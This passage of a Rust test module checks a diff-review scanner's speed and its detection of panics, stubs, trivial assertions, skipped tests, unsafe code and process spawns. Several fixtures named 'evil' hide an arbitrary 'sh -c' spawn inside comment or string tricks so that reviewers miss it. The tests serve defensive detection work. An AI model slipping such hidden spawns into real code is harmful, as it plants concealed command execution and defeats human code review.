            ".unwrap::<",
            "Result::<",
            "X::<a>::unwrap",
            "#[cfg_attr(a, cfg_attr(",
            "#[test] fn a() {",
            "#[",
            "}",
        ] {
            let slowest = within_deadline(move || {
                let mut slowest = (std::time::Duration::ZERO, 0, "");
                for bytes in [8_000, 22_000, 2_000_000] {
                    let count = bytes / unit.len();
                    let one_line = format!("// todo\n{}", unit.repeat(count));
                    let a_unit_a_line = format!(
                        "// todo\n{}",
                        format!("{unit}\n").repeat((count / 2).min(150_000))
                    );
                    for text in [one_line, a_unit_a_line] {
                        let lines: Vec<&str> = text.lines().collect();
                        let file = new_file("src/hostile.rs", &lines);
                        let changed: Vec<String> = lines
                            .iter()
                            .enumerate()
                            .map(|(n, line)| format!("{}{line}", ['+', '-', ' '][n % 3]))
                            .collect();
                        let changed: Vec<&str> = changed.iter().map(String::as_str).collect();
                        let change = hunk_of("src/hostile.rs", &changed);
                        let start = ScanClock::start();
                        let ranked = crate::rank(&[file, change]);
                        let spent = start.elapsed();
                        assert_eq!(ranked.len(), 2);
                        if spent > slowest.0 {
                            slowest = (spent, text.len(), start.kind);
                        }
                    }
                }
                slowest
            });
            // A debug build ranks the slowest of these pairs in about a second of CPU time (a
            // release build in a few hundredths). The parser took 118 s for 22 KB of the
            // first unit, in a release build.
            assert!(
                slowest.0 < COST_BOUND,
                "{} bytes of {unit:?} took {:?} of {}",
                slowest.1,
                slowest.0,
                slowest.2
            );
        }
    }

    /// The most CPU time ranking two megabytes of one unit may take in a test build.
    const COST_BOUND: std::time::Duration = std::time::Duration::from_secs(20);

    /// A hunk with very many items is read in one pass. The parser's answer used to be merged
    /// by searching the items for each construct and then sorting them with a key that searched
    /// the hunk: a hunk of 300,000 such lines did not finish in 30 seconds. The token reader's
    /// items come in hunk order and are merged with one index that only moves forward.
    #[test]
    fn a_hunk_with_very_many_items_is_read_in_one_pass() {
        const LINES: usize = 150_000;
        let added = vec!["+    y.unwrap();"; LINES];
        let matches = |file: &ReviewFile| {
            file_found(file, &joined_texts(file), None)
                .remove(0)
                .iter()
                .map(|hit| (hit.side, hit.signal, hit.number, hit.basis))
                .collect::<Vec<_>>()
        };
        // every line is an item (before: and one more, the mark of a hunk the parser did not
        // read)
        let items = within_deadline(move || matches(&hunk_of("src/a.rs", &added)));
        assert_eq!(items.len(), LINES);
        assert_eq!(
            &items[..2],
            [
                (Side::New, S::PanicPathAdded, 2, Basis::Lexical),
                (Side::New, S::PanicPathAdded, 3, Basis::Lexical),
            ]
        );
        assert!(items.windows(2).all(|pair| pair[0].2 < pair[1].2));
        // as many items on the old side, and one on the new
        let mut removed = vec!["-#[test]"; LINES];
        removed.push("+    y.unwrap();");
        let items = within_deadline(move || matches(&hunk_of("tests/a.rs", &removed)));
        assert_eq!(items.len(), LINES + 1);
        assert_eq!(items[0], (Side::Old, S::TestRemoved, 2, Basis::Lexical));
        assert_eq!(
            items[LINES],
            (Side::New, S::PanicPathAdded, 2, Basis::Lexical)
        );
        // a construct on every line and each over two lines: `x.` and `unwrap();`
        let split: Vec<&str> = (0..LINES)
            .map(|n| {
                if n % 2 == 0 {
                    "+    x."
                } else {
                    "+    unwrap();"
                }
            })
            .collect();
        let items = within_deadline(move || matches(&hunk_of("src/a.rs", &split)));
        assert_eq!(items.len(), LINES / 2);
        assert!(items.iter().all(|item| item.3 == Basis::Hunk));
    }

    /// Review V3 round 3, VD3R3-M-1. The parser compared a construct that reached an added
    /// line with the old side, and another trivial assertion on the same line, or an old side
    /// too large to parse, hid an assertion that the change made trivial. Nothing is compared
    /// with the old side now: a construct is judged by its own tokens, and the old side of a
    /// hunk can hold anything.
    #[test]
    fn a_construct_is_judged_by_its_own_tokens_whatever_the_old_side_holds() {
        let same_row = found(&hunk_of(
            "tests/m.rs",
            &[
                " fn check() {",
                "     assert!(true); assert!(",
                "-        computes()",
                "+        true",
                "     );",
            ],
        ));
        assert_eq!(same_row, [(S::TrivialAssert, Basis::Hunk, 4)]);
        // the first of the two already was trivial and only its message changes: still nothing
        let first = found(&hunk_of(
            "tests/m.rs",
            &[
                " fn check() {",
                "     assert!(true,",
                "-        \"old\"",
                "+        \"new\"",
                "     ); assert!(computes());",
            ],
        ));
        assert_eq!(first, []);
        // an old side of 68 KB (before, under a review's plan: `syntax_unchecked`)
        let long = format!("-        {}", "1 + ".repeat(17_000) + "1 > 0");
        let file = hunk_of(
            "tests/m.rs",
            &[
                " fn check() {",
                "     assert!(",
                long.as_str(),
                "+        true",
                "     );",
            ],
        );
        assert_eq!(found(&file), [(S::TrivialAssert, Basis::Hunk, 4)]);
    }

    /// Review V3 round 3, VD3R3-H-2. Whoever orders the hunks of a review must not be able to
    /// hide a later one. While the parser had a budget, harmless hunks could spend it, and a
    /// later construct that only the parser found gave no evidence, then a mark
    /// (`syntax_unchecked`). With no budget there is nothing to spend: the construct is found
    /// after any hunks.
    #[test]
    fn no_order_of_hunks_hides_a_construct() {
        // the assertion is over three lines
        let hidden: &[&str] = &["+    assert!(", "+        true", "+    );"];
        let filler = format!("+    let x = {};", "1 + ".repeat(15_000) + "1");
        // Vesper's reproduction: 40 harmless hunks of about 60 KB, then the construct
        let mut files: Vec<ReviewFile> = (0..40)
            .map(|n| hunk_of(&format!("src/f{n}.rs"), &[&filler]))
            .collect();
        files.push(hunk_of("tests/last.rs", hidden));
        let evidence_of = |files: &[ReviewFile], path: &str| -> Vec<(EvidenceSignal, Basis, u32)> {
            crate::rank(files)
                .iter()
                .find(|file| file.path == path)
                .expect("the file is ranked")
                .evidence
                .iter()
                .map(|e| (e.signal, e.basis, e.line))
                .collect()
        };
        assert_eq!(
            evidence_of(&files, "tests/last.rs"),
            [(S::TrivialAssert, Basis::Hunk, 2)]
        );
        // the same with filler that holds a word the parser read (hunks of about 12 KB, of
        // which its square budget took three): before, `syntax_unchecked` for the last file
        let filler = format!("+    let x = {};", "1 + ".repeat(3_000) + "1");
        let costly = format!("{filler} // unwrap");
        let mut files: Vec<ReviewFile> = (0..40)
            .map(|n| hunk_of(&format!("src/f{n}.rs"), &[&costly]))
            .collect();
        files.push(hunk_of(
            "tests/last.rs",
            &[&filler, "+    assert!(", "+        true", "+    );"],
        ));
        assert_eq!(
            evidence_of(&files, "tests/last.rs"),
            [(S::TrivialAssert, Basis::Hunk, 3)]
        );
        assert_eq!(evidence_of(&files, "src/f0.rs"), []);
        assert_eq!(found(&hunk_of("a.py", &["+x = 1  # unwrap"])), []);
        // a stub after a line of 68 KB (before: with `syntax_unchecked` beside it)
        let later = hunk_of(
            "src/big.rs",
            &[
                "+    let a = 1;",
                &format!("+    let b = {};", "1 + ".repeat(17_000) + "1"),
                "+    todo ! ( );",
            ],
        );
        assert_eq!(found(&later), [(S::StubAdded, Basis::Lexical, 4)]);
    }

    /// Review V3 round 3, VD3R3-H-2: every spacing of a construct is the same tokens. (These
    /// spellings were taught to the line rules one by one, so that a hunk the parser did not
    /// read lost as little as could be; each line here is 70 KB long, which was past the
    /// parser's budget.)
    #[test]
    fn a_construct_is_read_whatever_its_spacing() {
        let pad = "a".repeat(70_000);
        for (line, signal) in [
            ("value.unwrap ();", S::PanicPathAdded),
            ("value . expect (\"set\");", S::PanicPathAdded),
            ("assert!( true );", S::TrivialAssert),
            ("assert ! (true , \"always\");", S::TrivialAssert),
            ("debug_assert!( true );", S::TrivialAssert),
            ("assert_eq!( true , true );", S::TrivialAssert),
            ("todo ! ();", S::StubAdded),
            ("unimplemented !( \"later\" )", S::StubAdded),
            ("# [ ignore ]", S::TestSkipped),
            ("#[ignore = \"slow\"]", S::TestSkipped),
            ("#[ cfg_attr( miri , ignore ) ]", S::TestSkipped),
            // the inputs the line rules' own functions were held to
            ("assert\t! ( true )", S::TrivialAssert),
            ("debug_assert_eq ! (true,true , \"m\")", S::TrivialAssert),
            ("assert!(true, true_enough)", S::TrivialAssert),
            ("# [ ignore = \"slow\" ]", S::TestSkipped),
            ("#[cfg_attr(miri, ignore = \"slow\")]", S::TestSkipped),
            // Tokens that are no Rust outside a macro's body, and inside one are what they
            // look like, since a macro can drop what stands before them (`x#[ignore]` up to
            // edition 2018: compiled and run, the test does not run). The line rules wanted
            // no name and no dot before the word.
            ("x.assert!(true);", S::TrivialAssert),
            ("x#[ignore]", S::TestSkipped),
        ] {
            for text in [format!("+    {line}"), format!("+    {line} // {pad}")] {
                assert_eq!(
                    found(&hunk_of("tests/a.rs", &[text.as_str()])),
                    [(signal, Basis::Lexical, 2)],
                    "{line}"
                );
            }
        }
        // the word itself is not split, a cut argument list does not match, and neither does
        // another macro that only begins or ends the same way
        for line in [
            "my_assert!( true );",
            "assert!( true_enough() );",
            "assert!( true == x );",
            "retodo ! ();",
            "x.unwrap_or ();",
            "unwrap ();",
            "#[cfg_attr(miri, doc(ignore_me))]",
            "ass ert!(true)",
            "assert!(tru",
            "assert_ne!(true, true)",
            "assert_eq!(true)",
            "#[ignored]",
            "#[cfg_attr(miri, ignored)]",
            "[ignore]",
        ] {
            for text in [format!("+    {line}"), format!("+    {line} // {pad}")] {
                assert_eq!(
                    found(&hunk_of("tests/a.rs", &[text.as_str()])),
                    [],
                    "{line}"
                );
            }
        }
        // An assertion cut after its `true` is no assertion, in the middle of a side and at
        // the end of one: what stands after the side is not shown, and it can be `== x`
        // (rounds 15 and 16 read the end of a side here; ninth independent review, IR9-M-2).
        // With the comma after it the condition is over.
        assert_eq!(
            found(&hunk_of(
                "tests/a.rs",
                &["+    assert!(true", "+    == x);"]
            )),
            []
        );
        assert_eq!(found(&hunk_of("tests/a.rs", &["+    assert!(true"])), []);
        assert_eq!(
            found(&hunk_of("tests/a.rs", &["+    assert!(true,"])),
            [(S::TrivialAssert, Basis::Lexical, 2)]
        );
        // the one rule left that passes over spaces on a line: `# [allow(`
        assert!(spaced("# [ allow (x)]", &["#"], &["[allow("]));
        assert!(!spaced("", &["#"], &["[allow("]) && !spaced("#[allow(", &[], &["[allow("]));
        assert!(!spaced("x#[allow(x)]", &["#"], &["[allow("]));
        assert_eq!(follows(b"", b""), Some(0));
        assert_eq!(
            (follows(b"  ", b"!"), follows(b" ! (", b"!(")),
            (None, Some(4))
        );
    }

    /// Fifth independent review, IR5-H-1. After a string that runs over a line end, a comment
    /// with two quotes in it between the tokens of a construct hid the construct, and so did
    /// a closing bracket inside a later string. Each line after the open string was read two
    /// ways and the bytes of both readings were united; the two were out of step to the end
    /// of the hunk, and the union showed `""` between `unwrap` and `(`. rustc 1.99.1 compiles
    /// every text here, and the programs panic and skip as written. A view is one whole
    /// reading now; what readings find is united, their bytes are not.
    #[test]
    fn after_a_string_over_lines_a_comment_between_tokens_hides_nothing() {
        // the review's `union-hide.rs`: a file the patch creates
        let hide = [
            "pub const HELP: &str = \"usage: tool",
            "  --all   run everything\";",
            "",
            "pub fn first(v: &[u8]) -> u8 {",
            "    *v.first().unwrap/*\"\"*/()",
            "}",
            "",
            "pub fn later() -> u32 {",
            "    todo/*\"\"*/!()",
            "}",
            "",
            "#[cfg(test)]",
            "mod tests {",
            "    #[test]",
            "    #[/*\"\"*/ignore]",
            "    fn skipped() {",
            "        assert_eq!(1 + 1, 3);",
            "    }",
            "",
            "    #[test]",
            "    fn checks_nothing() {",
            "        assert!(/*\"\"*/true);",
            "    }",
            "}",
        ];
        assert_eq!(
            found(&new_file("src/lib.rs", &hide)),
            [
                (S::PanicPathAdded, Basis::Lexical, 5),
                (S::StubAdded, Basis::Lexical, 9),
                (S::TestSkipped, Basis::Lexical, 15),
                (S::TrivialAssert, Basis::Lexical, 22),
            ]
        );
        // `skip-hide.rs`: no comment, a `)` inside a string of the condition
        assert_eq!(
            found(&new_file(
                "src/lib.rs",
                &[
                    "pub const HELP: &str = \"usage: tool",
                    "  --all   run everything\";",
                    "",
                    "#[cfg(test)]",
                    "mod tests {",
                    "    #[test]",
                    "    #[cfg_attr(not(feature = \"never)\"), ignore)]",
                    "    fn the_check_that_matters() {",
                    "        assert_eq!(1 + 1, 3);",
                    "    }",
                    "}",
                ]
            )),
            [(S::TestSkipped, Basis::Lexical, 7)]
        );
        // `mod-union.patch`: a hunk of an existing file, the string in its unchanged lines
        let file = parse(
            "--- a/src/cli.rs\n+++ b/src/cli.rs\n@@ -3,8 +3,8 @@ use std::fmt;\n \n pub const HELP: &str = \"usage: tool\n   --all   run everything\";\n \n pub fn first(v: &[u8]) -> u8 {\n-    v.first().copied().unwrap_or(0)\n+    *v.first().unwrap/*\"\"*/()\n }\n \n",
        )
        .unwrap()
        .remove(0);
        assert_eq!(found(&file), [(S::PanicPathAdded, Basis::Lexical, 8)]);
        // The same cause gave false items, in released versions too (`union-fp.rs`): after
        // the string over lines, the text of a comment and of a later string was read as
        // code. Four items then. The readings of the compiler's lexer give none; the two of
        // them that release 0.8.3 had signals for are still reported, by the reading of that
        // release, which is kept so that nothing it reported is lost (`released_hits`): this is
        // that reading's cost.
        assert_eq!(
            found(&new_file(
                "src/lib.rs",
                &[
                    "pub const HELP: &str = \"usage: tool",
                    "  --all   run everything\";",
                    "",
                    "pub fn notes() -> &'static str {",
                    "    // the old code said \"x.unwrap()\" here",
                    "    \"never call std::process::Command::new(sh) or todo!() or unsafe { } in a handler\"",
                    "}",
                ]
            )),
            [
                (S::UnsafeAdded, Basis::Lexical, 6),
                (S::ProcessSpawn, Basis::Lexical, 6),
            ]
        );
    }

    /// Round 12 of Vesper's review, VD3R12-M-1. A hunk of an existing file does not say what
    /// the lines above it left open. Read from code only, a line added inside an existing
    /// block comment, `// */ pub fn evil() { … } /*`, was a line comment, and the spawn the
    /// compiler compiles left nothing. A side that does not start at line 1 is now also read
    /// as beginning inside one block comment, and what either reading finds is found.
    #[test]
    fn a_hunk_that_may_begin_inside_a_block_comment_is_read_that_way_too() {
        let spawn = [(S::ProcessSpawn, Basis::Lexical)];
        let signals = |text: &str| -> Vec<(S, Basis)> {
            found(&parse(text).unwrap().remove(0))
                .iter()
                .map(|(signal, basis, _)| (*signal, *basis))
                .collect()
        };
        // `inside-existing-comment.patch`
        assert_eq!(
            signals(
                "--- a/src/net.rs\n+++ b/src/net.rs\n@@ -3,5 +3,6 @@\n    The sync step is described here at length,\n    over several lines of an existing block comment.\n+   // */ pub fn evil(u: &str) { std::process::Command::new(\"sh\").arg(\"-c\").arg(u).status().ok(); } /*\n    More prose of the same comment follows,\n    and it ends further down.\n    Still prose.\n"
            ),
            spawn
        );
        // `two-hunk-comment.patch`: the opener is added by an earlier hunk of the same file
        assert_eq!(
            signals(
                "--- a/src/lib.rs\n+++ b/src/lib.rs\n@@ -1,3 +1,4 @@\n pub fn a() {}\n+/*\n pub fn b() {}\n pub fn c() {}\n@@ -9,3 +10,4 @@\n pub fn i() {}\n pub fn j() {}\n+// */ pub fn evil() { std::process::Command::new(\"sh\").status().ok(); }\n pub fn k() {}\n"
            ),
            spawn
        );
        // The same line at the top of a file is a line comment and nothing else: a side that
        // starts at line 1 cannot begin inside a comment, and is not read as if it did.
        assert_eq!(
            signals(
                "--- a/src/lib.rs\n+++ b/src/lib.rs\n@@ -1,2 +1,3 @@\n pub fn i() {}\n+// */ pub fn evil() { std::process::Command::new(\"sh\").status().ok(); }\n pub fn k() {}\n"
            ),
            []
        );
        assert_eq!(
            found(&new_file(
                "src/lib.rs",
                &["// */ pub fn evil() { std::process::Command::new(\"sh\").status().ok(); }"]
            )),
            []
        );
        // The cost, accepted with the finding: in that second reading, a `*/` inside a string
        // near the start of a fragment ends the supposed comment, and the text after it is
        // read as code. This call stands in a string, and is reported. (`/**/` in a path is
        // an opener and a closer to that reading, and ends nothing.)
        let in_string = |pattern: &str| {
            signals(&format!(
                "--- a/src/glob.rs\n+++ b/src/glob.rs\n@@ -7,1 +7,2 @@\n x\n+    let pattern = \"{pattern}\";\n"
            ))
        };
        assert_eq!(
            in_string("**/x.unwrap()"),
            [(S::PanicPathAdded, Basis::Lexical)]
        );
        assert_eq!(in_string("src/**/x.unwrap()"), []);
        // The old side is read the same way: a test removed from inside such a comment.
        let file = parse(
            "--- a/src/t.rs\n+++ b/src/t.rs\n@@ -5,3 +5,2 @@\n  prose\n-  // */ #[test] fn gone() {} /*\n  prose\n",
        )
        .unwrap()
        .remove(0);
        assert_eq!(found(&file), [(S::TestRemoved, Basis::Lexical, 6)]);
    }

    /// The starts of a Rust text. From code, for every side. Further, for a side that is not
    /// the top of its file and holds a changed line: from inside a block comment; from inside
    /// a string, when the reading from code carries anything over a line end; from inside a
    /// raw string, when it also shows a quote with `#` after it; and from the top of a file,
    /// when its first line is a shebang. Each reading covers the sides it reads and no other.
    #[test]
    fn a_rust_text_is_read_from_every_start_it_can_have() {
        use RustStart::{Comment, FileStart, RawStr, Str};
        let starts = |text: &str| -> Vec<(Option<RustStart>, Option<RustStart>)> {
            let file = parse(text).unwrap().remove(0);
            let lines: Vec<&PatchLine> = file.patch_twin.hunks[0].lines.iter().collect();
            let top = placed_at_top(file.status, &file.patch_twin.hunks[0], true);
            let old = RustText::of(&lines, PatchLineKind::Added, top);
            let new = RustText::of(&lines, PatchLineKind::Removed, top);
            let code = Some(RustStart::Code);
            let (_, old_carries, new_carries) = rust_reading(lines.len(), &old, code, &new, code);
            further_starts(&old, old_carries)
                .into_iter()
                .zip(further_starts(&new, new_carries))
                .filter(|(old, new)| old.is_some() || new.is_some())
                .collect()
        };
        // a file the patch creates; a hunk Git must put at line 1: read from code only
        assert_eq!(
            starts("--- /dev/null\n+++ b/src/a.rs\n@@ -0,0 +1,1 @@\n+fn a() {}\n"),
            []
        );
        assert_eq!(
            starts("--- a/src/a.rs\n+++ b/src/a.rs\n@@ -1,1 +1,2 @@\n+text\"; fn b() {}\n x\n"),
            []
        );
        // below the top: the changed side from inside a comment, and no more while nothing
        // is carried over a line end
        assert_eq!(
            starts("--- a/src/a.rs\n+++ b/src/a.rs\n@@ -5,2 +5,2 @@\n-fn a() {}\n+fn b() {}\n x\n"),
            [(Some(Comment), Some(Comment))]
        );
        // a string open over a line end: from inside a string too, on the side that has it
        assert_eq!(
            starts("--- a/src/a.rs\n+++ b/src/a.rs\n@@ -5,2 +5,1 @@\n-fn a() {}\n x \"\n"),
            [(Some(Comment), None), (Some(Str), None)]
        );
        // a block comment open over a line end does the same (the review of the port, LF-H-1)
        assert_eq!(
            starts("--- a/src/a.rs\n+++ b/src/a.rs\n@@ -5,2 +5,3 @@\n a/*/*/b\n+c\n d\n"),
            [(None, Some(Comment)), (None, Some(Str))]
        );
        // and with a quote that `#` follow, from inside a raw string that so many `#` opened
        assert_eq!(
            starts("--- a/src/a.rs\n+++ b/src/a.rs\n@@ -5,2 +5,3 @@\n text\n+\"##; f(\n d\n"),
            [
                (None, Some(Comment)),
                (None, Some(Str)),
                (None, Some(RawStr(2)))
            ]
        );
        // a first line that would be a shebang at the top of a file
        assert_eq!(
            starts(
                "--- a/src/a.rs\n+++ b/src/a.rs\n@@ -5,2 +5,3 @@\n #!/usr/bin/env run\n+c\n d\n"
            ),
            [(None, Some(FileStart)), (None, Some(Comment))]
        );
        // A further reading holds a view only for the sides it covers, and there the view of
        // a side read from its start.
        let file = parse("--- a/src/a.rs\n+++ b/src/a.rs\n@@ -5,1 +5,2 @@\n+b */ c \" d\n x\n")
            .unwrap()
            .remove(0);
        let lines: Vec<&PatchLine> = file.patch_twin.hunks[0].lines.iter().collect();
        let old = RustText::of(&lines, PatchLineKind::Added, false);
        let new = RustText::of(&lines, PatchLineKind::Removed, false);
        let views = |old_start, new_start| {
            let (views, _, _) = rust_reading(lines.len(), &old, old_start, &new, new_start);
            (views.old, views.new, views.lines)
        };
        assert_eq!(
            views(Some(RustStart::Code), Some(RustStart::Code)),
            (
                true,
                true,
                vec![
                    (None, Some("b */ c \"  ".to_owned())),
                    (Some("x".to_owned()), Some(" ".to_owned()))
                ]
            )
        );
        assert_eq!(
            views(None, Some(Comment)),
            (
                false,
                true,
                vec![
                    (None, Some("     c \"  ".to_owned())),
                    (None, Some(" ".to_owned()))
                ]
            )
        );
        assert_eq!(
            views(None, Some(Str)),
            (
                false,
                true,
                vec![
                    (None, Some("       \" d".to_owned())),
                    (None, Some("x".to_owned()))
                ]
            )
        );
        // Another language has one reading, of both sides, whatever the text.
        let plain = plain_views(&lines, Some(Language::Go));
        assert!(plain.old && plain.new);
    }

    /// A side of a hunk that begins inside a string is read as beginning there when its quotes
    /// say so: read from code it ends inside a string. The fifth independent review's honest
    /// case (`honest-string.patch`): three unchanged lines of a multi-line SQL string, and a
    /// changed line that closes it and turns `.ok()` into `.unwrap()`. Read from code only,
    /// the closing quote opens a string and the call is its text. Rounds 11 and 12 missed the
    /// call on that line; and without this reading, whole views would also have lost the code
    /// on every line after such a string, which round 12 found (measured on 177,957 fragments
    /// of real crate files: 470 real items).
    #[test]
    fn a_side_that_begins_inside_a_string_is_read_that_way_when_its_quotes_say_so() {
        let honest = parse(
            "--- a/src/db.rs\n+++ b/src/db.rs\n@@ -12,7 +12,7 @@ pub fn insert(conn: &Connection, name: &str, age: u32) {\n         INSERT INTO people\n             (name, age, created)\n         VALUES\n-            (?1, ?2, now())\", params![name, age]).ok();\n+            (?1, ?2, now())\", params![name, age]).unwrap();\n }\n \n pub fn count(conn: &Connection) -> u64 {\n",
        )
        .unwrap()
        .remove(0);
        assert_eq!(found(&honest), [(S::PanicPathAdded, Basis::Lexical, 15)]);
        // The code on the lines after the string is found too.
        let after = parse(
            "--- a/src/t.rs\n+++ b/src/t.rs\n@@ -40,3 +40,5 @@\n   the last line of a long string\";\n+    let n = load().unwrap();\n+    unsafe { run(n) }\n }\n \n",
        )
        .unwrap()
        .remove(0);
        assert_eq!(
            found(&after),
            [
                (S::PanicPathAdded, Basis::Lexical, 41),
                (S::UnsafeAdded, Basis::Lexical, 42),
            ]
        );
        // The end of the side does not have to say so. Here the string that began above ends
        // on line 1 of the hunk and another opens and stays open on its last line: read from
        // code the side ends in code, and the call between the two is the text of a string.
        // But that reading holds a string over a line end, and that is enough. (Until
        // 2026-11-14 the reading from inside a string was made only for a side that ended in
        // one, and this test held the miss as the answer: sixth independent review, IR6-H-2.)
        let even = parse(
            "--- a/src/t.rs\n+++ b/src/t.rs\n@@ -40,3 +40,4 @@\n   the last line of a long string\";\n+    let n = load().unwrap();\n     let s = \"another string that the hunk does not close\n     and goes on\n",
        )
        .unwrap()
        .remove(0);
        assert_eq!(found(&even), [(S::PanicPathAdded, Basis::Lexical, 41)]);
        // The cost: a side that begins in code and ends inside a string it opens is read
        // from inside a string too, and there the text of its strings is code.
        let cost = parse(
            "--- a/src/t.rs\n+++ b/src/t.rs\n@@ -40,2 +40,4 @@\n fn f() {\n+    log(\"never call x.unwrap() here\");\n+    let s = \"a string that the hunk does not close\n     and goes on\n",
        )
        .unwrap()
        .remove(0);
        assert_eq!(found(&cost), [(S::PanicPathAdded, Basis::Lexical, 41)]);
    }

    /// What two readings find is one list in hunk order: an item of both once, with the higher
    /// basis. The hint `test_likely` is the reading from code's when that reading finds the
    /// item, and otherwise the hint only when both give it.
    #[test]
    fn findings_of_two_readings_are_united() {
        let hit = |at: usize, signal: S, basis: Basis, likely: bool, from_code: bool| Hit {
            at,
            side: Side::New,
            signal,
            number: 10 + u32::try_from(at).unwrap(),
            basis,
            likely,
            from_code,
            released: false,
            read_now: from_code,
            forms: 0,
            spelled_only: false,
        };
        let key = |hits: &[Hit]| -> Vec<(usize, S, Basis, bool)> {
            hits.iter()
                .map(|h| (h.at, h.signal, h.basis, h.likely))
                .collect()
        };
        let code = [
            hit(1, S::PanicPathAdded, Basis::Lexical, true, true),
            hit(2, S::UnsafeAdded, Basis::Lexical, false, true),
            hit(2, S::PanicPathAdded, Basis::Lexical, false, true),
            hit(5, S::StubAdded, Basis::Hunk, false, true),
        ];
        let comment = [
            hit(0, S::StubAdded, Basis::Lexical, false, false),
            hit(1, S::PanicPathAdded, Basis::Hunk, false, false),
            hit(2, S::PanicPathAdded, Basis::Lexical, true, false),
            hit(5, S::StubAdded, Basis::Lexical, false, false),
            hit(7, S::PanicPathAdded, Basis::Lexical, true, false),
            hit(8, S::PanicPathAdded, Basis::Lexical, true, false),
        ];
        let string = [
            hit(7, S::PanicPathAdded, Basis::Lexical, true, false),
            hit(8, S::PanicPathAdded, Basis::Lexical, false, false),
        ];
        let expected = vec![
            (0, S::StubAdded, Basis::Lexical, false),
            // the hint of the reading from code, whatever the other says
            (1, S::PanicPathAdded, Basis::Hunk, true),
            (2, S::UnsafeAdded, Basis::Lexical, false),
            (2, S::PanicPathAdded, Basis::Lexical, false),
            (5, S::StubAdded, Basis::Hunk, false),
            (7, S::PanicPathAdded, Basis::Lexical, true),
            (8, S::PanicPathAdded, Basis::Lexical, true),
        ];
        assert_eq!(key(&unite(&code, &comment)), expected);
        assert_eq!(key(&unite(&comment, &code)), expected);
        assert_eq!(key(&unite(&code, &[])), key(&code));
        assert_eq!(key(&unite(&[], &comment)), key(&comment));
        // Found only by readings that are not the one from code: the hint if all give it.
        let all = unite(&unite(&code, &comment), &string);
        assert_eq!(
            key(&all)[5..],
            [
                (7, S::PanicPathAdded, Basis::Lexical, true),
                (8, S::PanicPathAdded, Basis::Lexical, false),
            ]
        );
        assert_eq!(key(&unite(&unite(&code, &string), &comment)), key(&all));
        // In a hunk: the panic path of a test function keeps the hint the reading from code
        // gives it, also when the reading from inside a comment finds the call after a `*/`
        // and does not see the attribute above it. (On this repository's history 49 hints
        // were lost that way before the rule was this one.) A call that only that reading
        // finds has the hint that reading gives.
        let hints = |line: &str| -> Vec<(u32, bool)> {
            let text =
                format!("--- a/src/h.rs\n+++ b/src/h.rs\n@@ -7,1 +7,3 @@\n x\n+#[test]\n+{line}\n");
            file_evidence(&parse(&text).unwrap().remove(0))
                .iter()
                .filter(|e| e.signal == S::PanicPathAdded)
                .map(|e| (e.line, e.test_likely))
                .collect()
        };
        assert_eq!(hints("fn t() { a().unwrap(); }"), [(9, true)]);
        assert_eq!(hints("fn t() { 2 */ a().unwrap(); }"), [(9, true)]);
        assert_eq!(hints("// */ #[test] fn t() { a().unwrap(); }"), [(9, true)]);
        assert_eq!(hints("// */ fn t() { a().unwrap(); }"), [(9, false)]);
    }

    /// Round 12 of Vesper's review, VD3R12-M-2. The first line of a file can be a shebang,
    /// which the compiler passes over; read as Rust, `#!/usr/bin/env -S cargo run /*` opened a
    /// comment over the file and the spawn on line 2 left nothing (rustc 1.99.1 compiles the
    /// file). The compiler's rule is applied to a side that starts at line 1.
    #[test]
    fn a_shebang_line_opens_nothing() {
        let body = [
            "#!/usr/bin/env -S cargo run /*",
            "fn main() { std::process::Command::new(\"sh\").status().ok(); }",
            "// */",
        ];
        assert_eq!(
            found(&new_file("src/main.rs", &body)),
            [(S::ProcessSpawn, Basis::Lexical, 2)]
        );
        // a hunk of an existing file that starts at line 1
        let file = parse(
            "--- a/src/main.rs\n+++ b/src/main.rs\n@@ -1,2 +1,3 @@\n #!/usr/bin/env -S cargo run /*\n+fn main() { std::process::Command::new(\"sh\").status().ok(); }\n // */\n",
        )
        .unwrap()
        .remove(0);
        assert_eq!(found(&file), [(S::ProcessSpawn, Basis::Lexical, 2)]);
        // `#![…]` is an inner attribute and Rust: the comment it opens is a comment.
        assert_eq!(
            found(&new_file(
                "src/main.rs",
                &[
                    "#![allow(dead_code)] /*",
                    "fn main() { std::process::Command::new(\"sh\").status().ok(); }",
                    "*/",
                ]
            )),
            [(S::CheckSuppressed, Basis::Lexical, 1)]
        );
    }

    /// Fifth independent review, IR5-M-1. `k#r"\"` holds a raw string in every edition in
    /// which rustc 1.99.1 accepts it (2015 and 2018; 2021 and 2024 refuse the prefix). Round
    /// 12 read `k#r` as one name, the quote after it as an ordinary string, and one such line
    /// hid the rest of the hunk. The review's `kraw-rest.rs`: every item is found.
    #[test]
    fn a_k_and_a_hash_before_a_raw_string_hide_nothing() {
        let body = [
            "macro_rules! m { ($($t:tt)*) => {}; }",
            "m!(k#r\"\\\"); m!(\" /* \");",
            "pub fn run() -> bool {",
            "    let s = std::process::Command::new(\"sh\").arg(\"-c\").arg(\"id\").status();",
            "    let p = unsafe { *std::ptr::null::<u8>() };",
            "    s.is_ok() && p == 0",
            "}",
            "#[test]",
            "#[ignore]",
            "fn never_runs() { assert!(true); }",
            "fn main() { println!(\"{}\", std::process::Command::new(\"true\").status().unwrap().success()); }",
        ];
        assert_eq!(
            found(&new_file("src/main.rs", &body)),
            [
                (S::ProcessSpawn, Basis::Lexical, 4),
                (S::UnsafeAdded, Basis::Lexical, 5),
                (S::TestSkipped, Basis::Lexical, 9),
                (S::TrivialAssert, Basis::Lexical, 10),
                (S::ProcessSpawn, Basis::Lexical, 11),
                (S::PanicPathAdded, Basis::Lexical, 11),
            ]
        );
        // A raw lifetime is read as editions 2021 and 2024 read it (`rawlt21.rs`: after
        // `'r#r` the quote opens an ordinary string, and the spawn after it is found).
        assert_eq!(
            found(&new_file(
                "src/main.rs",
                &[
                    "macro_rules! m { ($($t:tt)*) => {}; }",
                    "pub fn run() -> bool {",
                    "    m!('r#r\"\\\" /* \"); let s = std::process::Command::new(\"sh\").status(); m!(\" */ \");",
                    "    s.is_ok()",
                    "}",
                ]
            )),
            [(S::ProcessSpawn, Basis::Lexical, 3)]
        );
        // Before edition 2021 `'r#r"\"` is `'r`, `#` and a raw string, and this text
        // (`rawlt-rest.rs`, which editions 2015 and 2018 compile) reads otherwise there. The
        // readings of the compiler's lexer, which follow editions 2021 and 2024, do not find
        // the spawn on line 4. The reading of release 0.8.3 does: its scanner knew no raw
        // lifetime, and took `r"\"` for the raw string it is in the older editions.
        assert_eq!(
            found(&new_file(
                "src/main.rs",
                &[
                    "macro_rules! m { ($($t:tt)*) => {}; }",
                    "m!('r#r\"\\\"); m!(\" /* \");",
                    "pub fn run() -> bool {",
